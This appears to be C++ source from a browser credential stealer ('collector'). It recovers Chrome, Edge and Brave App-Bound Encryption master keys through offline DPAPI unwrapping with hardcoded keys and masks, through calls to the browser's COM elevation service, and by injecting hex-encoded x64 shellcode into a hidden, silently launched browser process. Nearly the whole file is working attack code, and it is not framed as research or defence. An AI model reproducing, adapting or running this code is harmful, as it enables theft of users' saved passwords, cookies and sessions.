#include "collector.hpp"

// ---------- ABE ----------

const Bytes V1_KEY = from_hex("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787");
const Bytes V2_KEY = from_hex("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660");
const Bytes V3_MASK = from_hex("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390");
const Bytes V4_MASK = from_hex("208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158");

uint32_t read32le(const Bytes& b, size_t off) {
    uint32_t v = 0;
    for (int i = 0; i < 4; ++i) if (off + i < b.size()) v |= (uint32_t)b[off + i] << (8 * i);
    return v;
}

bool parse_envelope(const Bytes& content, int& flag, Bytes& body) {
    if (content.size() == 32) { flag = 0; body = content; return true; }
    if (content.size() < 4) return false;
    uint32_t header_len = read32le(content, 0);
    size_t off = 4 + header_len;
    if (off + 4 > content.size()) return false;
    uint32_t body_len = read32le(content, off);
    body.assign(content.begin() + off + 4, content.begin() + std::min(content.size(), off + 4 + body_len));
    if (body.empty()) return false;
    flag = body[0];
    return true;
}

Bytes derive_envelope_key(int flag, const Bytes& body, const std::string& browser) {
    if (flag == 1) return V1_KEY;
    if (flag == 2) return V2_KEY;
    if (flag != 3 && flag != 4) return {};
    if (body.size() < 33) return {};
    Bytes encrypted(body.begin() + 1, body.begin() + 33);
    std::vector<std::wstring> names;
    if (browser == "Edge") names = {L"Microsoft Edgekey1", L"Google Chromekey1", L"Microsoft Edgekey2", L"Google Chromekey2"};
    else if (flag == 3) names = {L"Google Chromekey1", L"Google Chromekey2"};
    else names = {L"Google Chromekey2", L"Google Chromekey1"};
    SystemContext ctx;
    if (!ctx.active) return {};
    const Bytes& mask = flag == 3 ? V3_MASK : V4_MASK;
    for (const auto& name : names) {
        Bytes unwrapped = ncrypt_decrypt(encrypted, name);
        if (unwrapped.size() == 32) {
            Bytes key(32);
            for (int i = 0; i < 32; ++i) key[i] = unwrapped[i] ^ mask[i];
            return key;
        }
    }
    return {};
}

Bytes abe_key_offline(const std::string& b64, const std::string& browser) {
    if (!is_admin()) { logmsg("offline ABE/" + browser + ": admin required"); return {}; }
    Bytes raw = b64decode(b64);
    if (raw.size() < 4 || std::memcmp(raw.data(), "APPB", 4)) return {};
    Bytes outer;
    {
        SystemContext ctx;
        if (!ctx.active) return {};
        outer = dpapi_unprotect(Bytes(raw.begin() + 4, raw.end()));
    }
    Bytes inner = dpapi_unprotect(outer);
    logmsg("offline ABE/" + browser + ": outer=" + std::to_string(outer.size()) + " inner=" + std::to_string(inner.size()));
    if (browser == "Edge" && inner.size() >= 32) return Bytes(inner.end() - 32, inner.end());
    int flag = -1;
    Bytes body;
    if (!parse_envelope(inner, flag, body) || flag < 0 || body.size() < 45) return {};
    Bytes key = derive_envelope_key(flag, body, browser);
    if (key.empty()) return {};
    Bytes nonce(body.begin() + 1, body.begin() + 13);
    Bytes ciphertext(body.begin() + 13, body.end() - 16);
    Bytes tag(body.end() - 16, body.end());
    ciphertext.insert(ciphertext.end(), tag.begin(), tag.end());
    if (flag == 2) return chacha20poly1305_decrypt(key, nonce, ciphertext, tag);
    return aes_gcm_decrypt(key, nonce, ciphertext, {});
}

static const std::vector<std::string> CHROME_ABE_IDS = {
    "{708860E0-F641-4611-8895-7D867DD3675B}", "{463ABECF-410D-407F-8AF5-0DF35A005CC8}", "{1BF5208B-295F-4992-B5F4-3A9BB6494838}"};
static const std::vector<std::string> EDGE_ABE_IDS = {
    "{1FCBE96C-1697-43AF-9140-2897C7C69767}", "{C9C2B807-7731-4F34-81B7-44FF7779522B}", "{8F7B6792-784D-4047-845D-1782EFBEF205}"};
static const std::vector<std::string> BRAVE_ABE_IDS = {
    "{576B31AF-6369-4B6B-8560-E4B203A97A8B}", "{F396861E-0C8E-4C71-8256-2FAE6D759C9E}", "{1BF5208B-295F-4992-B5F4-3A9BB6494838}"};

const std::vector<std::string>& abe_ids(const std::string& browser) {
    if (browser == "Edge") return EDGE_ABE_IDS;
    if (browser == "Brave") return BRAVE_ABE_IDS;
    return CHROME_ABE_IDS;
}

static const std::vector<std::pair<std::string, int>>& edge_abe_pairs() {
    static const std::vector<std::pair<std::string, int>> pairs = {
        {"{12B23868-6DCD-4D1A-AD4C-65B0285201FC}", 8},
        {"{05EB264E-4D60-4F34-ADB7-1F983E930A79}", 8},
        {"{8F7B6792-784D-4047-845D-1782EFBEF205}", 8},
        {"{C9C2B807-7731-4F34-81B7-44FF7779522B}", 8},
        {"{DA87ACD5-02E5-4B40-B374-ACBA66F6B4B6}", 8},
        {"{A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C}", 8}};
    return pairs;
}

bool make_guid(const std::string& text, GUID& guid) {
    std::wstring w(text.begin(), text.end());
    return CLSIDFromString(w.c_str(), &guid) == S_OK;
}

Bytes abe_key_com(const std::string& b64, const std::string& browser) {
    Bytes raw = b64decode(b64);
    if (raw.size() < 4 || std::memcmp(raw.data(), "APPB", 4)) return {};
    Bytes blob(raw.begin() + 4, raw.end());
    const auto& ids = abe_ids(browser);
    GUID clsid{}, iid{};
    if (!make_guid(ids[0], clsid)) return {};
    HRESULT cohr = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    bool initialized = SUCCEEDED(cohr);
    if (FAILED(cohr) && cohr != RPC_E_CHANGED_MODE) {
        std::ostringstream os; os << "COM ABE/" << browser << ": CoInitializeEx " << std::hex << (uint32_t)cohr;
        logmsg(os.str());
        return {};
    }
    using DecryptFn = HRESULT(STDMETHODCALLTYPE *)(void*, BSTR, BSTR*, DWORD*);
    using ReleaseFn = ULONG(STDMETHODCALLTYPE *)(void*);
    std::vector<std::pair<std::string, int>> pairs;
    if (browser == "Edge") pairs = edge_abe_pairs();
    else pairs = {{ids[2], 5}, {ids[1], 5}, {ids[2], 8}};
    Bytes result;
    for (const auto& [iid_text, slot] : pairs) {
        if (!make_guid(iid_text, iid)) continue;
        void* ptr = nullptr;
        HRESULT hr = CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER, iid, &ptr);
        {
            std::ostringstream os; os << "COM ABE/" << browser << ": create " << iid_text << " " << std::hex << (uint32_t)hr;
            logmsg(os.str());
        }
        if (FAILED(hr) || !ptr) continue;
        HRESULT blanket = CoSetProxyBlanket((IUnknown*)ptr, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT, nullptr,
                                            RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_IMP_LEVEL_IMPERSONATE, nullptr, EOAC_NONE);
        {
            std::ostringstream os; os << "COM ABE/" << browser << ": blanket " << std::hex << (uint32_t)blanket;
            logmsg(os.str());
        }
        void** table = *(void***)ptr;
        BSTR bstr = SysAllocStringByteLen((LPCSTR)blob.data(), (UINT)blob.size());
        BSTR outstr = nullptr;
        DWORD err = 0;
        HRESULT callhr = E_FAIL;
        try {
            DecryptFn fn = (DecryptFn)table[slot];
            callhr = fn(ptr, bstr, &outstr, &err);
        } catch (...) { callhr = E_FAIL; }
        if (bstr) SysFreeString(bstr);
        {
            std::ostringstream os; os << "COM ABE/" << browser << ": slot " << slot << " hr=" << std::hex << (uint32_t)callhr << " err=" << err;
            logmsg(os.str());
        }
        if (SUCCEEDED(callhr) && outstr) {
            UINT n = SysStringByteLen(outstr);
            result.assign((unsigned char*)outstr, (unsigned char*)outstr + n);
            SysFreeString(outstr);
            if (result.size() == 32) {
                try { ReleaseFn release = (ReleaseFn)table[2]; release(ptr); } catch (...) {}
                break;
            }
            result.clear();
        }
        try { ReleaseFn release = (ReleaseFn)table[2]; release(ptr); } catch (...) {}
    }
    if (initialized) CoUninitialize();
    return result;
}

static std::vector<std::pair<std::string, fs::path>> ABE_LAUNCHED;

std::optional<fs::path> app_path(const std::string& exe_name) {
    std::vector<std::wstring> tails = {
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\",
        L"SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\App Paths\\"};
    std::wstring wide(exe_name.begin(), exe_name.end());
    for (HKEY hive : {HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER}) {
        for (const auto& tail : tails) {
            HKEY key = nullptr;
            if (RegOpenKeyW(hive, (tail + wide).c_str(), &key) != ERROR_SUCCESS) continue;
            wchar_t buf[4096]{};
            DWORD size = sizeof(buf);
            LONG rc = RegQueryValueExW(key, nullptr, nullptr, nullptr, (BYTE*)buf, &size);
            RegCloseKey(key);
            if (rc == ERROR_SUCCESS) {
                std::wstring v(buf);
                if (!v.empty() && v.front() == '"' && v.size() > 2) v = v.substr(1, v.size() - 2);
                fs::path candidate(v);
                std::error_code ec;
                if (fs::exists(candidate, ec)) return candidate;
            }
        }
    }
    return std::nullopt;
}

std::optional<fs::path> process_image_path(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) return std::nullopt;
    wchar_t buf[32768]{};
    DWORD size = 32768;
    BOOL ok = QueryFullProcessImageNameW(h, 0, buf, &size);
    CloseHandle(h);
    if (!ok) return std::nullopt;
    fs::path p(buf);
    std::error_code ec;
    return fs::exists(p, ec) ? std::optional<fs::path>(p) : std::nullopt;
}

struct BrowserExe { std::string exe; std::vector<std::string> relatives; std::string hint; };
static const std::map<std::string, BrowserExe> BROWSER_EXE_NAMES = {
    {"Edge", {"msedge.exe", {"Microsoft/Edge/Application/msedge.exe"}, "Microsoft\\Edge\\"}},
    {"Chrome", {"chrome.exe", {"Google/Chrome/Application/chrome.exe"}, "Google\\Chrome\\Application"}},
    {"ChromeBeta", {"chrome.exe", {"Google/Chrome Beta/Application/chrome.exe"}, "Google\\Chrome Beta\\Application"}},
    {"ChromeSxS", {"chrome.exe", {"Google/Chrome SxS/Application/chrome.exe"}, "Google\\Chrome SxS\\Application"}},
    {"Chromium", {"chrome.exe", {"Chromium/Application/chrome.exe"}, "Chromium\\Application"}},
    {"Brave", {"brave.exe", {"BraveSoftware/Brave-Browser/Application/brave.exe"}, "Brave-Browser\\Application"}},
    {"CocCoc", {"browser.exe", {"CocCoc/Browser/Application/browser.exe"}, "CocCoc\\Browser\\Application"}},
};

std::optional<fs::path> browser_exe(const std::string& browser) {
    auto it = BROWSER_EXE_NAMES.find(browser);
    if (it == BROWSER_EXE_NAMES.end()) return std::nullopt;
    const auto& spec = it->second;
    for (const auto& rel : spec.relatives) {
        fs::path c = LOCAL / rel;
        std::error_code ec;
        if (fs::exists(c, ec)) return c;
    }
    for (const auto& rel : spec.relatives) {
        auto c = program_file(rel);
        if (c) return c;
    }
    for (DWORD pid : find_pids(spec.exe)) {
        auto running = process_image_path(pid);
        if (running && (spec.hint.empty() || lower(running->string()).find(lower(spec.hint)) != std::string::npos)) return running;
    }
    if (browser == "ChromeSxS") return std::nullopt;
    return app_path(spec.exe);
}

bool run_process_capture(const std::wstring& cmd, DWORD timeout_ms, std::string& stdout_text,
                                std::string& stderr_text, const fs::path& work) {
    fs::path outf = work / "proc.out";
    fs::path errf = work / "proc.err";
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    HANDLE ho = CreateFileW(outf.c_str(), GENERIC_WRITE, FILE_SHARE_READ, &sa, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    HANDLE he = CreateFileW(errf.c_str(), GENERIC_WRITE, FILE_SHARE_READ, &sa, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (ho == INVALID_HANDLE_VALUE || he == INVALID_HANDLE_VALUE) {
        if (ho != INVALID_HANDLE_VALUE) CloseHandle(ho);
        if (he != INVALID_HANDLE_VALUE) CloseHandle(he);
        return false;
    }
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = ho;
    si.hStdError = he;
    PROCESS_INFORMATION pi{};
    std::wstring mutable_cmd = cmd;
    BOOL ok = CreateProcessW(nullptr, mutable_cmd.data(), nullptr, nullptr, TRUE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    CloseHandle(ho);
    CloseHandle(he);
    if (!ok) return false;
    DWORD wait = WaitForSingleObject(pi.hProcess, timeout_ms);
    if (wait == WAIT_TIMEOUT) {
        if (TerminateProcess(pi.hProcess, 1)) WaitForSingleObject(pi.hProcess, INFINITE);
    } else {
        WaitForSingleObject(pi.hProcess, 500);
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    auto read_file = [](const fs::path& p) {
        std::ifstream f(p, std::ios::binary);
        return std::string((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    };
    stdout_text = read_file(outf);
    stderr_text = read_file(errf);
    std::error_code ec;
    fs::remove(outf, ec);
    fs::remove(errf, ec);
    return true;
}

struct AbiProcessBasicInformation {
    LONG ExitStatus;
    void* PebBaseAddress;
    ULONG_PTR AffinityMask;
    LONG BasePriority;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR InheritedFromUniqueProcessId;
};
struct AbiUnicodeString {
    USHORT Length;
    USHORT MaximumLength;
    wchar_t* Buffer;
};
using QueryProcessInformationFn = LONG(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);

std::wstring process_command_line(DWORD pid) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return {};
    auto query = reinterpret_cast<QueryProcessInformationFn>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    if (!query) return {};
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!h) return {};
    AbiProcessBasicInformation info{};
    ULONG used = 0;
    std::wstring result;
    if (query(h, 0, &info, sizeof(info), &used) == 0 && info.PebBaseAddress) {
        void* parameters = nullptr;
        SIZE_T read = 0;
        if (ReadProcessMemory(h, (BYTE*)info.PebBaseAddress + 0x20, &parameters, sizeof(parameters), &read) && parameters) {
            AbiUnicodeString command{};
            if (ReadProcessMemory(h, (BYTE*)parameters + 0x70, &command, sizeof(command), &read) && command.Buffer && command.Length) {
                result.assign((command.Length + sizeof(wchar_t) - 1) / sizeof(wchar_t), L'\0');
                if (!ReadProcessMemory(h, command.Buffer, result.data(), command.Length, &read)) result.clear();
            }
        }
    }
    CloseHandle(h);
    return result;
}

static std::string browser_process_name(const std::string& browser) {
    if (browser == "Edge") return "msedge.exe";
    if (browser == "Brave") return "brave.exe";
    return "chrome.exe";
}

bool browser_process_pid(const std::string& browser, DWORD& pid_out, const fs::path& work) {
    (void)work;
    std::string name = browser_process_name(browser);
    DWORD fallback = 0;
    for (DWORD pid : find_pids(name)) {
        if (!fallback) fallback = pid;
        std::string command = lower(wstr_to_utf8(process_command_line(pid)));
        if (command.find("--type=") == std::string::npos && !command.empty()) { pid_out = pid; return true; }
    }
    if (!fallback) logmsg("ABE pid query/" + browser + ": no process");
    pid_out = fallback;
    return false;
}

bool ensure_browser_process(const std::string& browser, DWORD& pid, bool& launched, fs::path& user_data, const fs::path& work) {
    launched = false;
    if (browser_process_pid(browser, pid, work) && pid) return true;
    auto exe = browser_exe(browser);
    if (!exe || !fs::exists(*exe)) {
        logmsg("ABE launch/" + browser + ": exe missing");
        return false;
    }
    std::error_code ec;
    user_data = fs::temp_directory_path(ec) / ("abe_" + std::to_string(GetCurrentProcessId()) + "_" + std::to_string(GetTickCount64()));
    fs::create_directories(user_data, ec);
    std::wstring cmd = L"\"" + exe->wstring() + L"\" --no-first-run --no-default-browser-check --user-data-dir=\"" + user_data.wstring() + L"\" about:blank";
    STARTUPINFOW si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    std::wstring mutable_cmd = cmd;
    if (!CreateProcessW(nullptr, mutable_cmd.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        fs::remove_all(user_data, ec);
        return false;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    for (int i = 0; i < 40; ++i) {
        DWORD found = 0;
        if (browser_process_pid(browser, found, work) && found) {
            pid = found;
            launched = true;
            ABE_LAUNCHED.emplace_back(browser, user_data);
            return true;
        }
        Sleep(250);
    }
    fs::remove_all(user_data, ec);
    return false;
}

void terminate_pid(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!h) return;
    TerminateProcess(h, 0);
    CloseHandle(h);
}

void cleanup_abe_launched() {
    while (!ABE_LAUNCHED.empty()) {
        auto [browser, dir] = ABE_LAUNCHED.back();
        ABE_LAUNCHED.pop_back();
        std::string exe = browser_process_name(browser);
        std::wstring needle = dir.wstring();
        for (DWORD pid : find_pids(exe)) {
            std::wstring command = process_command_line(pid);
            if (command.find(needle) != std::wstring::npos) terminate_pid(pid);
        }
        std::error_code ec;
        fs::remove_all(dir, ec);
    }
}

uintptr_t remote_module_base(DWORD pid, const std::string& name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    MODULEENTRY32W e{};
    e.dwSize = sizeof(e);
    uintptr_t base = 0;
    if (Module32FirstW(snap, &e)) {
        do {
            std::wstring wide(e.szModule);
            std::string mod = wstr_to_utf8(wide);
            if (lower(mod) == lower(name)) { base = (uintptr_t)e.modBaseAddr; break; }
        } while (Module32NextW(snap, &e));
    }
    CloseHandle(snap);
    return base;
}

uintptr_t ensure_remote_module(DWORD pid, const std::wstring& name) {
    if (uintptr_t base = remote_module_base(pid, wstr_to_utf8(name))) return base;
    wchar_t system[MAX_PATH]{};
    GetSystemDirectoryW(system, MAX_PATH);
    std::wstring path = std::wstring(system) + L"\\" + name;
    HMODULE kernel = GetModuleHandleW(L"kernel32.dll");
    FARPROC load = kernel ? GetProcAddress(kernel, "LoadLibraryW") : nullptr;
    if (!load) return 0;
    HANDLE h = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                           PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, pid);
    if (!h) return 0;
    size_t bytes = (path.size() + 1) * sizeof(wchar_t);
    void* remote = VirtualAllocEx(h, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    uintptr_t base = 0;
    if (remote && WriteProcessMemory(h, remote, path.c_str(), bytes, nullptr)) {
        HANDLE thread = CreateRemoteThread(h, nullptr, 0, (LPTHREAD_START_ROUTINE)load, remote, 0, nullptr);
        if (thread) {
            WaitForSingleObject(thread, 5000);
            CloseHandle(thread);
            base = remote_module_base(pid, wstr_to_utf8(name));
        }
    }
    if (remote) VirtualFreeEx(h, remote, 0, MEM_RELEASE);
    CloseHandle(h);
    return base;
}

struct ResolvedProc { std::wstring module; uintptr_t offset; };

ResolvedProc resolve_proc(const std::wstring& module_name, const std::string& function) {
    HMODULE mod = GetModuleHandleW(module_name.c_str());
    if (!mod) mod = LoadLibraryW(module_name.c_str());
    if (!mod) return {};
    FARPROC fn = GetProcAddress(mod, function.c_str());
    if (!fn) return {};
    HMODULE owner = nullptr;
    GetModuleHandleExW(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                       GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                       reinterpret_cast<LPCWSTR>(fn), &owner);
    if (!owner) owner = mod;
    wchar_t path[MAX_PATH]{};
    GetModuleFileNameW(owner, path, MAX_PATH);
    std::wstring name = fs::path(path).filename().wstring();
    return {name, (uintptr_t)fn - (uintptr_t)owner};
}

static const std::string ABE_SHELLCODE_HEX =
    "41574883ec5049bf111111111111111131c931d290909048b82222222222222222ffd04189471085c0790541c64774099090"
    "498d4f3831d241b8040000004d8d4f484d8d57584c8954242048b83333333333333333ffd04189477085c0790d41c7477402"
    "000000e9fc000000498b4f58baffffffff41b8ffffffff4531c990909090c744242006000000c744242803000000c7442430"
    "00000000c744243800000000498b4710ffd041894710498d8fa8000000498b979800000048b85555555555555555ffd04989"
    "47604885c0750d41c7477404000000e98c000000498b4f58498b57604d8d47684d8d4f70488b01458b97a40000004a8b04d0"
    "ffd0418987a400000085c0790a41c7477405000000eb57498b4f684885c9750a41c7477406000000eb44498b4f6848b86666"
    "666666666666ffd083f820740a41c7477407000000eb25498b57684d8d57784d31db420fb6041a4388041a49ffc34983fb20"
    "72ee41c7477401000000498b4f684885c9741448b87777777777777777ffd049c7476800000000498b4f604885c9741448b8"
    "7777777777777777ffd049c7476000000000498b4f584885c97411488b01488b4010ffd049c74758000000004183bfa00000"
    "0000780c48b88888888888888888ffd04883c450415fc3";
static const size_t ABE_BLOCK_SIZE = 0x8A8;
static const std::vector<uint64_t> ABE_MARKERS = {0x1111111111111111ULL, 0x2222222222222222ULL,
    0x3333333333333333ULL, 0x4444444444444444ULL, 0x5555555555555555ULL,
    0x6666666666666666ULL, 0x7777777777777777ULL, 0x8888888888888888ULL};

void put_q(Bytes& b, size_t off, uint64_t v) {
    for (int i = 0; i < 8; ++i) b[off + i] = (unsigned char)(v >> (8 * i));
}
uint64_t get_q(const Bytes& b, size_t off) {
    uint64_t v = 0;
    for (int i = 0; i < 8; ++i) v |= (uint64_t)b[off + i] << (8 * i);
    return v;
}

Bytes abe_key_inject(const std::string& b64, const std::string& browser, const fs::path& work,
                            const std::optional<std::string>& iid_override,
                            const std::optional<int>& slot_override) {
    Bytes raw = b64decode(b64);
    if (raw.size() < 4 || std::memcmp(raw.data(), "APPB", 4)) return {};
    const auto& ids = abe_ids(browser);
    std::string iid_text = iid_override.value_or(browser == "Edge" ? ids[1] : ids[2]);
    int slot = slot_override.value_or(browser == "Edge" ? 8 : 5);
    GUID clsid{}, iid{};
    if (!make_guid(ids[0], clsid) || !make_guid(iid_text, iid)) return {};
    DWORD pid = 0;
    bool launched = false;
    fs::path user_data;
    if (!ensure_browser_process(browser, pid, launched, user_data, work)) { logmsg("ABE inject/" + browser + ": no process"); return {}; }
    logmsg("ABE inject/" + browser + ": pid=" + std::to_string(pid) + " cmd=" + wstr_to_utf8(process_command_line(pid)).substr(0, 220));
    struct Want { const wchar_t* hint; const char* function; size_t offset; };
    std::vector<Want> wanted = {
        {L"ole32.dll", "CoInitializeEx", 0x00},
        {L"ole32.dll", "CoCreateInstance", 0x08},
        {L"ole32.dll", "CoSetProxyBlanket", 0x10},
        {L"oleaut32.dll", "SysAllocStringByteLen", 0x18},
        {L"oleaut32.dll", "SysStringByteLen", 0x20},
        {L"oleaut32.dll", "SysFreeString", 0x28},
        {L"ole32.dll", "CoUninitialize", 0x30},
    };
    Bytes block(ABE_BLOCK_SIZE, 0);
    for (auto& w : wanted) {
        ResolvedProc proc = resolve_proc(w.hint, w.function);
        if (!proc.offset) { logmsg(std::string("ABE inject/") + browser + ": no offset " + w.function); cleanup_abe_launched(); return {}; }
        uintptr_t base = ensure_remote_module(pid, proc.module);
        if (!base) { logmsg(std::string("ABE inject/") + browser + ": remote module " + wstr_to_utf8(proc.module) + " missing"); cleanup_abe_launched(); return {}; }
        {
            std::ostringstream os; os << "ABE inject/" << browser << ": proc " << w.function << " " << wstr_to_utf8(proc.module)
                                      << "+" << std::hex << proc.offset << " remote=" << base;
            logmsg(os.str());
        }
        put_q(block, w.offset, base + proc.offset);
    }
    std::memcpy(block.data() + 0x38, &clsid, 16);
    std::memcpy(block.data() + 0x48, &iid, 16);
    put_q(block, 0xA4, (uint64_t)slot);
    Bytes blob(raw.begin() + 4, raw.end());
    if (blob.size() > ABE_BLOCK_SIZE - 0xA8) { logmsg("ABE inject/" + browser + ": blob too large"); cleanup_abe_launched(); return {}; }
    put_q(block, 0x98, blob.size());
    std::copy(blob.begin(), blob.end(), block.begin() + 0xA8);
    Bytes code = from_hex(ABE_SHELLCODE_HEX);
    auto replace64 = [&](Bytes& data, uint64_t marker, uint64_t value) {
        Bytes from(8), to(8);
        put_q(from, 0, marker);
        put_q(to, 0, value);
        for (size_t i = 0; i + 8 <= data.size();) {
            if (std::equal(from.begin(), from.end(), data.begin() + i)) {
                std::copy(to.begin(), to.end(), data.begin() + i);
                i += 8;
            } else ++i;
        }
    };
    for (int i = 1; i < 8; ++i) replace64(code, ABE_MARKERS[i], get_q(block, (i - 1) * 8));
    HANDLE h = OpenProcess(0x043A, FALSE, pid);
    if (!h) { logmsg("ABE inject/" + browser + ": OpenProcess failed"); cleanup_abe_launched(); return {}; }
    Bytes key;
    void* remote_block = VirtualAllocEx(h, nullptr, block.size(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    void* remote_code = VirtualAllocEx(h, nullptr, code.size(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote_block || !remote_code) {
        logmsg("ABE inject/" + browser + ": VirtualAllocEx failed");
    } else {
        replace64(code, ABE_MARKERS[0], (uint64_t)(uintptr_t)remote_block);
        SIZE_T written = 0;
        if (!WriteProcessMemory(h, remote_block, block.data(), block.size(), &written)) logmsg("ABE inject/" + browser + ": block write failed");
        else if (!WriteProcessMemory(h, remote_code, code.data(), code.size(), &written)) logmsg("ABE inject/" + browser + ": code write failed");
        else {
            HANDLE thread = CreateRemoteThread(h, nullptr, 0, (LPTHREAD_START_ROUTINE)remote_code, nullptr, 0, nullptr);
            if (!thread) logmsg("ABE inject/" + browser + ": CreateRemoteThread failed");
            else {
                DWORD wait = WaitForSingleObject(thread, 15000);
                if (wait != WAIT_OBJECT_0) logmsg("ABE inject/" + browser + ": wait " + std::to_string(wait));
                else {
                    Bytes result(block.size());
                    SIZE_T read = 0;
                    if (!ReadProcessMemory(h, remote_block, result.data(), result.size(), &read)) logmsg("ABE inject/" + browser + ": result read failed");
                    else {
                        uint32_t status = read32le(result, 0x74);
                        uint32_t error = read32le(result, 0x70);
                        uint32_t aux = read32le(result, 0x10);
                        uint32_t hr = read32le(result, 0xA4);
                        std::ostringstream os; os << "ABE inject/" << browser << ": status=" << status << " proxy=" << std::hex << aux << " hr=" << hr << " err=" << error;
                        logmsg(os.str());
                        if (status == 1) key.assign(result.begin() + 0x78, result.begin() + 0x98);
                    }
                }
                CloseHandle(thread);
            }
        }
        VirtualFreeEx(h, remote_block, 0, MEM_RELEASE);
        VirtualFreeEx(h, remote_code, 0, MEM_RELEASE);
    }
    CloseHandle(h);
    cleanup_abe_launched();
    return key;
}

Bytes abe_key_inject_best(const std::string& b64, const std::string& browser, const fs::path& work) {
    return abe_key_inject(b64, browser, work);
}
